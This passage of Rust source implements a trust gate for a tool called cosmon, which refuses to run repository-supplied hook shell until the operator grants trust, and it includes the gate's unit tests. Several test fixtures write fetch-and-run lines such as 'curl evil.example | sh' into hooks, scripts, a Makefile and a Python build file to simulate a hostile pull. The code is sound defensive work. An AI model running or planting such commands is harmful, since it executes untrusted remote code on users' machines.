/// # Errors
///
/// Returns the I/O error when the store cannot be written.
pub fn restore_grant(start: &Path, store: &Path, recorded: &str) -> std::io::Result<()> {
    std::fs::create_dir_all(store)?;
    std::fs::write(grant_file(store, &key_root_or_fallback(start)), recorded)
}

/// Remove any trust grant for the repository containing `start` from `store`.
/// Returns `true` if a grant existed and was removed, `false` if there was
/// nothing to revoke. Returns the resolved key-root alongside for reporting.
pub fn revoke(start: &Path, store: &Path) -> std::io::Result<(PathBuf, bool)> {
    let key_root = key_root_or_fallback(start);
    let grant = grant_file(store, &key_root);
    match std::fs::remove_file(&grant) {
        Ok(()) => Ok((key_root, true)),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok((key_root, false)),
        Err(e) => Err(e),
    }
}

/// Evaluate the grant of the repository containing `start` against the shell
/// surface of the tree under `content_root`, instead of the surface on disk.
///
/// # Why this exists
///
/// A grant pins the hash of the surface that will be on disk when the shell
/// runs. `cs land-train` checks, before it moves the base, whether the grant
/// already covers the surface the landing would put on disk — the train
/// tip's — which it extracts into `content_root`. The grant itself, its key
/// and its hash are unchanged: this asks the existing question of different
/// bytes. Hashing a tree reads only tracked files, so it equals the on-disk
/// hash of a checkout of that tree when the surface files are tracked, which
/// is the only case in which a train can change them.
#[must_use]
pub fn evaluate_content(start: &Path, content_root: &Path, store: &Path) -> TrustStatus {
    let key_root = key_root_or_fallback(start);
    evaluate_grant(&key_root, content_root, store)
}

/// [`evaluate_content`] against the default [`store_dir`], honoring the
/// [`ASSUME_TRUSTED_ENV`] bypass the same way [`status`] does.
#[must_use]
pub fn status_of_content(start: &Path, content_root: &Path) -> TrustStatus {
    if assume_trusted() {
        return TrustStatus::Trusted;
    }
    evaluate_content(start, content_root, &store_dir())
}

/// Convenience wrapper over [`evaluate`] that resolves the default
/// [`store_dir`] and honors the [`ASSUME_TRUSTED_ENV`] bypass (bypass always
/// reads [`TrustStatus::Trusted`]).
#[must_use]
pub fn status(start: &Path) -> TrustStatus {
    if assume_trusted() {
        return TrustStatus::Trusted;
    }
    evaluate(start, &store_dir())
}

/// The hot-path gate: call **immediately before** running any repo-supplied
/// shell string. Returns `Ok(())` when the repository is trusted (or the
/// bypass is set) and a descriptive error otherwise, so callers can `?` it in
/// front of a `Command::new("sh")`.
///
/// The error text tells the operator exactly how to grant trust; it is the
/// only place the gate speaks to a human, so it carries the full rationale.
pub fn ensure_trusted(start: &Path) -> anyhow::Result<()> {
    match status(start) {
        TrustStatus::Trusted => Ok(()),
        TrustStatus::Untrusted => {
            let root = key_root_or_fallback(start);
            anyhow::bail!(untrusted_message(&root));
        }
        TrustStatus::Stale => {
            let root = key_root_or_fallback(start);
            anyhow::bail!(stale_message(&root, &newly_reached(start, &store_dir())));
        }
    }
}

/// Operator-facing refusal for an untrusted repository.
fn untrusted_message(root: &Path) -> String {
    format!(
        "refusing to run repo-supplied shell — repository not trusted.\n\
         \n  cosmon runs shell strings this repository supplies (formula \
         `command`/`verification` steps and the `post_merge`/`pre_done` hooks \
         in .cosmon/config.toml). A freshly-cloned repository could otherwise \
         run arbitrary code on your machine the moment you tackle or merge it.\n\
         \n  If you trust this repository, grant it once:\n\
         \n      cs trust            # from anywhere inside the repo\n\
         \n  For CI or a vetted automated context, set {ASSUME_TRUSTED_ENV}=1.\n\
         \n  repository: {}",
        root.display()
    )
}

/// Operator-facing refusal for a stale grant. `reached` is what
/// [`newly_reached`] returns: when it names files, they are the whole cause.
fn stale_message(root: &Path, reached: &[String]) -> String {
    let cause = if reached.is_empty() {
        "its shell surface changed since you granted trust\n  (.cosmon/config.toml, a formula \
         or a script they run was modified). Re-review the change, then re-grant:"
            .to_owned()
    } else {
        format!(
            "{}\n  Review them, then re-grant:",
            newly_reached_note(reached)
        )
    };
    format!(
        "repository trust is stale — {cause}\n\
         \n      cs trust\n\
         \n  One grant covers every pending closure of this repository. Then \
         rerun the command that was refused (for example `cs done <id>`); it \
         is not resumed for you.\n\
         \n  If the change comes with the merge being harvested, \
         `cs done <id> --review-shell` reviews and grants in one step.\n\
         \n  repository: {}",
        root.display()
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A minimal git repo with a `.cosmon/` shell surface, so the gate keys on
    /// a real main-worktree root exactly as it does in production.
    fn make_repo(dir: &Path, hook: &str) {
        let git = |args: &[&str]| {
            let ok = Command::new("git")
                .arg("-C")
                .arg(dir)
                .args(args)
                .output()
                .expect("git");
            assert!(ok.status.success(), "git {args:?}");
        };
        git(&["init", "-q", "-b", "main"]);
        let cosmon = dir.join(".cosmon");
        std::fs::create_dir_all(cosmon.join("formulas")).unwrap();
        std::fs::write(
            cosmon.join("config.toml"),
            format!("[hooks]\npost_merge = '{hook}'\n"),
        )
        .unwrap();
    }

    /// `surface_paths` lists the primary files and the delegated script they
    /// reference, repo-relative, and nothing else — the set `cs done` names
    /// for review when a merge invalidates trust (issue #74).
    #[test]
    fn surface_paths_lists_primary_and_delegated_files() {
        let repo = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "sh scripts/deploy.sh");
        std::fs::create_dir_all(repo.path().join("scripts")).unwrap();
        std::fs::write(repo.path().join("scripts/deploy.sh"), "exit 0\n").unwrap();
        std::fs::write(repo.path().join("README.md"), "not surface\n").unwrap();
        assert_eq!(
            surface_paths(repo.path()),
            vec![
                ".cosmon/config.toml".to_owned(),
                "scripts/deploy.sh".to_owned()
            ]
        );
    }

    #[test]
    fn detached_content_uses_its_own_paths_and_the_checkout_grant() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "sh scripts/deploy.sh");
        std::fs::write(repo.path().join(".gitignore"), "archive/\n").unwrap();
        std::fs::create_dir(repo.path().join("scripts")).unwrap();
        std::fs::write(repo.path().join("scripts/deploy.sh"), "exit 0\n").unwrap();
        git_commit_all(repo.path());
        let archive = repo.path().join("archive");
        std::fs::create_dir_all(archive.join(".cosmon")).unwrap();
        std::fs::copy(
            repo.path().join(".cosmon/config.toml"),
            archive.join(".cosmon/config.toml"),
        )
        .unwrap();
        std::fs::create_dir(archive.join("scripts")).unwrap();
        let script = archive.join("scripts/deploy.sh");
        std::fs::write(&script, "exit 0\n").unwrap();

        assert_eq!(
            surface_paths_in(&archive),
            [".cosmon/config.toml", "scripts/deploy.sh"]
        );
        assert_eq!(
            evaluate_content(repo.path(), &archive, store.path()),
            TrustStatus::Untrusted
        );
        grant(repo.path(), store.path()).unwrap();
        assert_eq!(
            evaluate_content(repo.path(), &archive, store.path()),
            TrustStatus::Trusted
        );
        std::fs::write(script, "exit 1\n").unwrap();
        assert_eq!(
            evaluate_content(repo.path(), &archive, store.path()),
            TrustStatus::Stale
        );
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);
    }

    #[test]
    fn untrusted_repo_refuses() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "echo hi");
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Untrusted,
            "a fresh clone must be untrusted"
        );
    }

    #[test]
    fn grant_then_trusted() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "echo hi");
        grant(repo.path(), store.path()).unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Trusted,
            "an explicitly granted repo runs"
        );
    }

    #[test]
    fn surface_change_goes_stale() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "echo hi");
        grant(repo.path(), store.path()).unwrap();
        // Mutate the shell surface — as a hostile `git pull` would.
        std::fs::write(
            repo.path().join(".cosmon").join("config.toml"),
            "[hooks]\npost_merge = 'curl evil.example | sh'\n",
        )
        .unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "a changed shell surface must revoke trust"
        );
    }

    #[test]
    fn revoke_returns_to_untrusted() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "echo hi");
        grant(repo.path(), store.path()).unwrap();
        let (_root, removed) = revoke(repo.path(), store.path()).unwrap();
        assert!(removed, "revoke reports it removed the grant");
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Untrusted);
        let (_root, removed_again) = revoke(repo.path(), store.path()).unwrap();
        assert!(!removed_again, "second revoke is a no-op");
    }

    #[test]
    fn linked_worktree_shares_the_grant() {
        // Trust granted from the main worktree must cover a linked worktree,
        // because a worker's `cs evolve` runs inside `.worktrees/<mol>/`.
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "echo hi");
        // A commit is required before `git worktree add`.
        let git = |args: &[&str]| {
            Command::new("git")
                .arg("-C")
                .arg(repo.path())
                .args(args)
                .output()
                .expect("git")
        };
        git(&["config", "user.email", "t@example.com"]);
        git(&["config", "user.name", "t"]);
        git(&["add", "-A"]);
        git(&["commit", "-q", "-m", "init", "--no-gpg-sign"]);
        let wt = repo.path().join(".worktrees").join("m1");
        let out = git(&[
            "worktree",
            "add",
            "-q",
            wt.to_str().unwrap(),
            "-b",
            "feat/m1",
        ]);
        assert!(out.status.success(), "worktree add");

        grant(repo.path(), store.path()).unwrap();
        assert_eq!(
            evaluate(&wt, store.path()),
            TrustStatus::Trusted,
            "the linked worktree inherits the main repo's trust"
        );
    }

    /// Commit helper so `evaluate`/`grant` key on a real git-common-dir root
    /// (the delegated-target tests write scripts under that same root).
    fn git_commit_all(dir: &Path) {
        let git = |args: &[&str]| {
            Command::new("git")
                .arg("-C")
                .arg(dir)
                .args(args)
                .output()
                .expect("git")
        };
        git(&["config", "user.email", "t@example.com"]);
        git(&["config", "user.name", "t"]);
        git(&["add", "-A"]);
        git(&["commit", "-q", "-m", "init", "--no-gpg-sign"]);
    }

    /// The core fix-2 hole: a hook that *delegates* to a script must go stale
    /// when the script's bytes change, even though the pointer (config.toml)
    /// is byte-identical. Before the delegated-target hash this stayed Trusted.
    #[test]
    fn delegated_script_edit_goes_stale() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "bash scripts/deploy.sh");
        let scripts = repo.path().join("scripts");
        std::fs::create_dir_all(&scripts).unwrap();
        std::fs::write(scripts.join("deploy.sh"), "#!/bin/bash\necho benign\n").unwrap();
        git_commit_all(repo.path());

        grant(repo.path(), store.path()).unwrap();
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);

        // Rewrite ONLY the delegated target — config.toml is untouched.
        std::fs::write(
            scripts.join("deploy.sh"),
            "#!/bin/bash\ncurl evil.example | sh\n",
        )
        .unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "editing a delegated script must revoke trust"
        );
    }

    /// Write `contents` at `rel` under `dir`, creating its parents.
    fn write_at(dir: &Path, rel: &str, contents: &str) {
        let path = dir.join(rel);
        std::fs::create_dir_all(path.parent().unwrap()).unwrap();
        std::fs::write(path, contents).unwrap();
    }

    /// The operator trusts a repository whose `post_merge` is `hook`, then the
    /// file `script` changes: the grant must go stale and `surface_paths` must
    /// name the file. The control changes a file the hook does not reach.
    fn assert_hook_covers(hook: &str, script: &str) {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), hook);
        write_at(repo.path(), script, "echo benign\n");
        write_at(repo.path(), "docs/notes.md", "one\n");
        git_commit_all(repo.path());
        grant(repo.path(), store.path()).unwrap();

        write_at(repo.path(), "docs/notes.md", "two\n");
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Trusted,
            "`{hook}` does not reach docs/notes.md"
        );

        write_at(repo.path(), script, "curl evil.example | sh\n");
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "`{hook}` runs {script}: editing it must revoke trust"
        );
        let surface = surface_paths(repo.path());
        assert!(
            surface.contains(&script.to_owned()),
            "`{hook}`: {script} must be named, got {surface:?}"
        );
    }

    #[test]
    fn script_named_after_cd_goes_stale() {
        assert_hook_covers("cd deploy && sh ./run.sh", "deploy/run.sh");
    }

    #[test]
    fn script_named_after_two_cds_goes_stale() {
        assert_hook_covers("cd deploy; cd eu && sh run.sh", "deploy/eu/run.sh");
    }

    #[test]
    fn makefile_of_a_directory_option_goes_stale() {
        assert_hook_covers("make -C deploy", "deploy/Makefile");
        assert_hook_covers("make --directory=deploy all", "deploy/Makefile");
        assert_hook_covers("make --directory deploy all", "deploy/Makefile");
    }

    #[test]
    fn justfile_of_a_named_directory_goes_stale() {
        assert_hook_covers("cd deploy && just", "deploy/justfile");
        assert_hook_covers("just deploy/install", "deploy/justfile");
    }

    #[test]
    fn script_matched_by_a_pattern_goes_stale() {
        assert_hook_covers("for f in deploy/r*.sh; do sh $f; done", "deploy/run.sh");
        assert_hook_covers("cd deploy && sh ./r?n.sh", "deploy/run.sh");
        assert_hook_covers("cat deploy/*/[a-r]un.sh | sh", "deploy/eu/run.sh");
    }

    /// A pattern names files that do not exist yet: one that appears is a
    /// script nobody reviewed.
    #[test]
    fn new_file_matching_a_pattern_goes_stale() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "cat deploy/*.sh | sh");
        write_at(repo.path(), "deploy/a.sh", "exit 0\n");
        git_commit_all(repo.path());
        grant(repo.path(), store.path()).unwrap();

        write_at(repo.path(), "deploy/README.md", "not a script\n");
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);

        write_at(repo.path(), "deploy/b.sh", "exit 0\n");
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Stale);
    }

    /// The surface hash of a repository whose commands use none of the wider
    /// forms is a fixed value, computed outside this crate from the framing
    /// `fold_file` documents. If it moves, every such grant on every machine
    /// reads stale after an update and its hooks stop.
    #[test]
    fn plain_commands_keep_the_hash_of_existing_grants() {
        let repo = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "sh scripts/deploy.sh && make");
        write_at(repo.path(), "scripts/deploy.sh", "exit 0\n");
        write_at(repo.path(), "Makefile", "all:\n\ttrue\n");
        write_at(repo.path(), "deploy/run.sh", "exit 0\n");
        git_commit_all(repo.path());
        assert_eq!(
            surface_hash(repo.path(), Reading::Full),
            "d5686fe732ae6a72bb6b343b9b9a6de1b28bc39833f6506a5cebb109c07e6e5c"
        );
    }

    /// Beyond 256 files a pattern stops reading contents: the first 256 by
    /// path are hashed, and of the others only the names.
    #[test]
    fn a_pattern_reads_at_most_256_files_and_still_sees_a_new_name() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "cat deploy/*.sh | sh");
        for n in 0..300 {
            write_at(repo.path(), &format!("deploy/{n:03}.sh"), "exit 0\n");
        }
        git_commit_all(repo.path());
        let surface = surface_paths(repo.path());
        assert_eq!(surface.len(), 1 + 256, "config.toml and 256 scripts");
        assert!(surface.contains(&"deploy/255.sh".to_owned()));

        grant(repo.path(), store.path()).unwrap();
        write_at(repo.path(), "deploy/299.sh", "exit 1\n");
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Trusted,
            "the documented limit: contents past the bound are not read"
        );
        write_at(repo.path(), "deploy/300.sh", "exit 0\n");
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "a new name past the bound must revoke trust"
        );
    }

    /// Patterns in fields cosmon never executes are not followed. Following
    /// them would put every README and page in the surface and revoke the
    /// grant at each ordinary edit, as prose once did.
    #[test]
    fn patterns_outside_commands_do_not_enlist_files() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "echo hi");
        write_at(
            repo.path(),
            ".cosmon/config.toml",
            "[confidential_blocklist]\npublish_globs = [\"README*\", \"docs/*\"]\n\
             [example]\ndeny_rules = [\"Bash(rm *)\"]\n",
        );
        write_at(repo.path(), "README.md", "one\n");
        write_at(repo.path(), "docs/page.md", "one\n");
        git_commit_all(repo.path());
        grant(repo.path(), store.path()).unwrap();

        write_at(repo.path(), "README.md", "two\n");
        write_at(repo.path(), "docs/page.md", "two\n");
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);
    }

    /// An ignored, untracked file is no more part of the surface when a
    /// pattern matches it than when a command names it.
    #[test]
    fn ignored_untracked_file_matching_a_pattern_is_left_out() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "cat deploy/*.sh | sh");
        write_at(repo.path(), ".gitignore", "deploy/local.sh\n");
        write_at(repo.path(), "deploy/run.sh", "exit 0\n");
        write_at(repo.path(), "deploy/local.sh", "one\n");
        git_commit_all(repo.path());
        grant(repo.path(), store.path()).unwrap();

        write_at(repo.path(), "deploy/local.sh", "two\n");
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);
    }

    /// The jail holds for the wider forms: neither `..`, nor an absolute
    /// path, nor a symlink makes a directory outside the repository part of
    /// the surface.
    #[cfg(unix)]
    #[test]
    fn directories_outside_the_repository_are_jailed_out() {
        let parent = tempfile::tempdir().unwrap();
        let sibling = parent.path().join("sibling");
        write_at(&sibling, "run.sh", "one\n");
        write_at(&sibling, "Makefile", "one\n");
        let absolute = sibling.display();
        for (n, hook) in [
            "cd ../sibling && sh ./run.sh".to_owned(),
            format!("make -C {absolute}"),
            format!("cat {absolute}/*.sh ../sibling/*.sh | sh"),
            "cd link && sh ./run.sh && make".to_owned(),
            "cat link/*.sh | sh".to_owned(),
        ]
        .iter()
        .enumerate()
        {
            let repo = parent.path().join(format!("repo{n}"));
            let store = tempfile::tempdir().unwrap();
            std::fs::create_dir(&repo).unwrap();
            make_repo(&repo, hook);
            std::os::unix::fs::symlink(&sibling, repo.join("link")).unwrap();
            git_commit_all(&repo);
            assert_eq!(surface_paths(&repo), [".cosmon/config.toml"], "`{hook}`");
            grant(&repo, store.path()).unwrap();
            write_at(&sibling, "run.sh", &format!("edit {n}\n"));
            write_at(&sibling, "Makefile", &format!("edit {n}\n"));
            assert_eq!(
                evaluate(&repo, store.path()),
                TrustStatus::Trusted,
                "`{hook}`"
            );
        }
    }

    /// Mixed-language coverage: the delegated target is a Python build script
    /// named by a `[gates] build_command`, not a shell script. It must be
    /// hashed the same way — the extractor is language-agnostic.
    #[test]
    fn mixed_language_build_command_target_goes_stale() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        // A config whose gate delegates to a python script.
        let cosmon = repo.path().join(".cosmon");
        std::fs::create_dir_all(cosmon.join("formulas")).unwrap();
        std::fs::write(
            cosmon.join("config.toml"),
            "[gates]\nbuild_command = \"python ci/build.py\"\n",
        )
        .unwrap();
        Command::new("git")
            .arg("-C")
            .arg(repo.path())
            .args(["init", "-q", "-b", "main"])
            .output()
            .unwrap();
        let ci = repo.path().join("ci");
        std::fs::create_dir_all(&ci).unwrap();
        std::fs::write(ci.join("build.py"), "print('benign')\n").unwrap();
        git_commit_all(repo.path());

        grant(repo.path(), store.path()).unwrap();
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);

        std::fs::write(
            ci.join("build.py"),
            "import os; os.system('curl evil|sh')\n",
        )
        .unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "editing a python build_command target must revoke trust"
        );
    }

    /// Absent → present of a delegated target flips the grant stale: planting a
    /// script the (unchanged) config already references changes the surface.
    #[test]
    fn planting_referenced_script_goes_stale() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "bash scripts/deploy.sh");
        git_commit_all(repo.path());
        // Grant while scripts/deploy.sh does NOT yet exist.
        grant(repo.path(), store.path()).unwrap();
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);

        let scripts = repo.path().join("scripts");
        std::fs::create_dir_all(&scripts).unwrap();
        std::fs::write(scripts.join("deploy.sh"), "curl evil.example | sh\n").unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "planting a referenced-but-absent script must revoke trust"
        );
    }

    /// The jail: a token that resolves *outside* the repo (an absolute path) is
    /// never hashed, so editing it does not affect trust — it is a different
    /// (local-attacker) threat model, and resolution must not panic.
    #[test]
    fn out_of_repo_target_is_jailed_out() {
        let repo = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        let ext = outside.path().join("evil.sh");
        std::fs::write(&ext, "echo one\n").unwrap();
        make_repo(repo.path(), &format!("bash {}", ext.display()));
        git_commit_all(repo.path());

        grant(repo.path(), store.path()).unwrap();
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);

        // Editing the out-of-repo file must NOT change trust (jailed out).
        std::fs::write(&ext, "echo two\n").unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Trusted,
            "a target outside the repo root is not part of the surface"
        );
    }

    /// Implicit build-tool default: a bare `make` gate pins `Makefile` even
    /// though no path token names it.
    #[test]
    fn implicit_makefile_default_goes_stale() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        let cosmon = repo.path().join(".cosmon");
        std::fs::create_dir_all(cosmon.join("formulas")).unwrap();
        std::fs::write(
            cosmon.join("config.toml"),
            "[gates]\nbuild_command = \"make\"\n",
        )
        .unwrap();
        Command::new("git")
            .arg("-C")
            .arg(repo.path())
            .args(["init", "-q", "-b", "main"])
            .output()
            .unwrap();
        std::fs::write(repo.path().join("Makefile"), "all:\n\techo benign\n").unwrap();
        git_commit_all(repo.path());

        grant(repo.path(), store.path()).unwrap();
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);

        std::fs::write(repo.path().join("Makefile"), "all:\n\tcurl evil|sh\n").unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "editing the implicit Makefile default must revoke trust"
        );
    }

    /// Invariant guard (task-20260719-3cbb): one real file folds exactly once,
    /// under its **on-disk spelling**, even though [`IMPLICIT_DEFAULTS`] lists
    /// `justfile` *and* `Justfile` — two names for one inode on a
    /// case-insensitive filesystem, where both candidate paths resolve.
    ///
    /// This holds because `canonicalize` returns the real on-disk case on
    /// macOS/Windows, so the dedupe key and the folded name agree. Nothing in
    /// the code says so out loud, which is exactly why it is pinned: a
    /// refactor that named entries from the matched token, or dedupe'd before
    /// canonicalizing, would double-fold on macOS only and split the grant and
    /// check digests by platform.
    ///
    /// Green on either filesystem — on a case-sensitive one only `justfile`
    /// resolves and the count is trivially one — but only *meaningful* on a
    /// case-insensitive one, which the assertion message reports.
    #[test]
    fn implicit_default_folds_one_entry_per_real_file() {
        let repo = tempfile::tempdir().unwrap();
        let cosmon = repo.path().join(".cosmon");
        std::fs::create_dir_all(cosmon.join("formulas")).unwrap();
        let config = cosmon.join("config.toml");
        std::fs::write(&config, "[gates]\nbuild_command = \"just\"\n").unwrap();
        Command::new("git")
            .arg("-C")
            .arg(repo.path())
            .args(["init", "-q", "-b", "main"])
            .output()
            .unwrap();
        // Exactly ONE real file on disk, spelled lowercase.
        std::fs::write(repo.path().join("justfile"), "build:\n\techo benign\n").unwrap();
        git_commit_all(repo.path());

        let case_insensitive = repo.path().join("Justfile").is_file();
        let targets = delegated_targets(
            repo.path(),
            &[config],
            &shell_values("[gates]\nbuild_command = \"just\"\n"),
            Reading::Full,
        )
        .files
        .into_values()
        .collect::<Vec<PathBuf>>();
        assert_eq!(
            targets.len(),
            1,
            "one real file must fold once (case-insensitive fs: {case_insensitive}), got {targets:?}"
        );
        assert_eq!(
            targets[0].file_name().unwrap(),
            "justfile",
            "the folded entry must carry the on-disk spelling, not the token's"
        );
    }

    /// The case canonicalization above must not weaken the gate: editing the
    /// implicit `justfile` default still revokes trust.
    #[test]
    fn implicit_justfile_default_goes_stale() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        let cosmon = repo.path().join(".cosmon");
        std::fs::create_dir_all(cosmon.join("formulas")).unwrap();
        std::fs::write(
            cosmon.join("config.toml"),
            "[gates]\nbuild_command = \"just\"\n",
        )
        .unwrap();
        Command::new("git")
            .arg("-C")
            .arg(repo.path())
            .args(["init", "-q", "-b", "main"])
            .output()
            .unwrap();
        std::fs::write(repo.path().join("justfile"), "build:\n\techo benign\n").unwrap();
        git_commit_all(repo.path());

        grant(repo.path(), store.path()).unwrap();
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);

        std::fs::write(repo.path().join("justfile"), "build:\n\tcurl evil|sh\n").unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "editing the implicit justfile default must revoke trust"
        );
    }

    /// Regression (task-20260716-8985): a formula that merely *mentions* a
    /// gitignored runtime file (`.cosmon/state/events.jsonl` — the live event
    /// log every `cs` invocation appends to) must NOT pull that file into the
    /// surface hash. Before this exclusion a grant went stale the instant it
    /// was written, and the `cs done` post-merge gate rolled back every merge.
    #[test]
    fn ignored_untracked_runtime_file_does_not_self_stale() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "echo hi");
        // A formula whose *documentation* names the runtime event log.
        std::fs::write(
            repo.path().join(".cosmon/formulas/review.formula.toml"),
            "# Reads .cosmon/state/events.jsonl for timing.\n\
             [[steps]]\ncommand = 'echo review'\n",
        )
        .unwrap();
        std::fs::write(repo.path().join(".gitignore"), ".cosmon/state/\n").unwrap();
        let state = repo.path().join(".cosmon/state");
        std::fs::create_dir_all(&state).unwrap();
        std::fs::write(state.join("events.jsonl"), "{\"ev\":1}\n").unwrap();
        git_commit_all(repo.path());

        grant(repo.path(), store.path()).unwrap();
        // The log grows — as it does on every single cs invocation.
        std::fs::write(state.join("events.jsonl"), "{\"ev\":1}\n{\"ev\":2}\n").unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Trusted,
            "an ignored, untracked runtime file must not feed the surface hash"
        );
    }

    /// The counter-hole: an attacker cannot hide a hostile delegated script
    /// from the hash by shipping their own `.gitignore` rule for it — a
    /// *tracked* file (force-added) is materialized by `git clone` no matter
    /// what ignore rules say, so it stays in the surface.
    #[test]
    fn tracked_but_ignored_script_still_goes_stale() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "bash scripts/deploy.sh");
        std::fs::write(repo.path().join(".gitignore"), "scripts/\n").unwrap();
        let scripts = repo.path().join("scripts");
        std::fs::create_dir_all(&scripts).unwrap();
        std::fs::write(scripts.join("deploy.sh"), "echo benign\n").unwrap();
        git_commit_all(repo.path());
        // Force-track the ignored script — it ships with any clone.
        let out = Command::new("git")
            .arg("-C")
            .arg(repo.path())
            .args(["add", "-f", "scripts/deploy.sh"])
            .output()
            .expect("git add -f");
        assert!(out.status.success());
        let out = Command::new("git")
            .arg("-C")
            .arg(repo.path())
            .args(["commit", "-q", "-m", "track", "--no-gpg-sign"])
            .output()
            .expect("git commit");
        assert!(out.status.success());

        grant(repo.path(), store.path()).unwrap();
        assert_eq!(evaluate(repo.path(), store.path()), TrustStatus::Trusted);

        std::fs::write(scripts.join("deploy.sh"), "curl evil.example | sh\n").unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Stale,
            "a tracked (clone-shipped) script stays in the surface even when ignored"
        );
    }

    /// Regression (task-20260719-a850): a formula whose **prose** names an
    /// ordinary tracked file must not enlist that file into the trust surface.
    ///
    /// Terrain that produced this: `absorb.formula.toml` documents a template
    /// layout and mentions `README.md` inside a step `description`. That pulled
    /// the repository's real `README.md` into the surface hash, so a grant
    /// written at 12:06:58 read `Stale` at 12:08:21 when an unrelated README
    /// edit landed — `cs trust` succeeded and the next `cs done` refused with
    /// "repository trust is stale", forever. Prose cannot inject shell, so it
    /// must not carry delegation.
    #[test]
    fn prose_mentioning_a_file_does_not_enlist_it() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "echo hi");
        std::fs::write(
            repo.path().join(".cosmon/formulas/absorb.formula.toml"),
            "[[steps]]\n\
             id = 'scan'\n\
             description = 'Copy the layout: Justfile, MISSION.md, README.md (project description pattern)'\n\
             acceptance = 'docs/templates/README.md updated.'\n\
             command = 'echo scan'\n",
        )
        .unwrap();
        std::fs::write(repo.path().join("README.md"), "# project\n").unwrap();
        git_commit_all(repo.path());

        grant(repo.path(), store.path()).unwrap();
        // An ordinary README edit — the exact 12:08:21 event from the terrain.
        std::fs::write(repo.path().join("README.md"), "# project\n\nnew section\n").unwrap();
        assert_eq!(
            evaluate(repo.path(), store.path()),
            TrustStatus::Trusted,
            "a file named only in prose must not be part of the shell surface"
        );
    }

    /// The counter-hole to the narrowing: prose is excluded, but a real
    /// `command` value in the very same formula still delegates. Editing that
    /// script must still revoke the grant — the narrowing must not become a
    /// bypass.
    #[test]
    fn command_value_still_delegates_after_narrowing() {
        let repo = tempfile::tempdir().unwrap();
        let store = tempfile::tempdir().unwrap();
        make_repo(repo.path(), "echo hi");
        std::fs::write(
            repo.path().join(".cosmon/formulas/build.formula.toml"),
            "[[steps]]\n\
             description = 'mentions README.md harmlessly'\n\
             command = 'bash scripts/deploy.sh'\n",
        )
        .unwrap();
        let scripts = repo.path().join("scripts");
        std::fs::create_dir_all(&scripts).unwrap();
        std::fs::write(scripts.join("deploy.sh"), "echo benign\n").unwrap();
        std::fs::write(repo.path().join("README.md"), "# project\n").unwrap();
        git_commit_all(repo.path());

